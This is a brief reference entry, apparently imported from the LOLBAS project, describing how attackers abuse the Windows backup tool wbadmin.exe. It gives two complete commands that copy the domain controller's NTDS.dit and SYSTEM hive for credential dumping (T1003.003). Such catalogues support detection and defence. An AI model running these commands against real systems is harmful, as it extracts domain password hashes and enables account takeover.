---
title: "wbadmin.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, dump]
---
# wbadmin.exe

Windows Backup Administration utility

## How attackers use it
- **Dump** (T1003.003): Extract NTDS.dit and SYSTEM hive into backup virtual hard drive file (.vhdx)
  `wbadmin start backup -backupTarget:{PATH_ABSOLUTE:folder} -include:C:\Windows\NTDS\NTDS.dit,C:\Windows\System32\config\SYSTEM -quiet`
- **Dump** (T1003.003): Restore a version of NTDS.dit and SYSTEM hive into file path. The command `wbadmin get versions` can be used to find version identifiers.
  `wbadmin start recovery -version:<VERSIONIDENTIFIER> -recoverytarget:{PATH_ABSOLUTE:folder} -itemtype:file -items:C:\Windows\NTDS\NTDS.dit,C:\Windows\System32\config\SYSTEM -notRestoreAcl -quiet`

## Normal locations
- `C:\Windows\System32\wbadmin.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
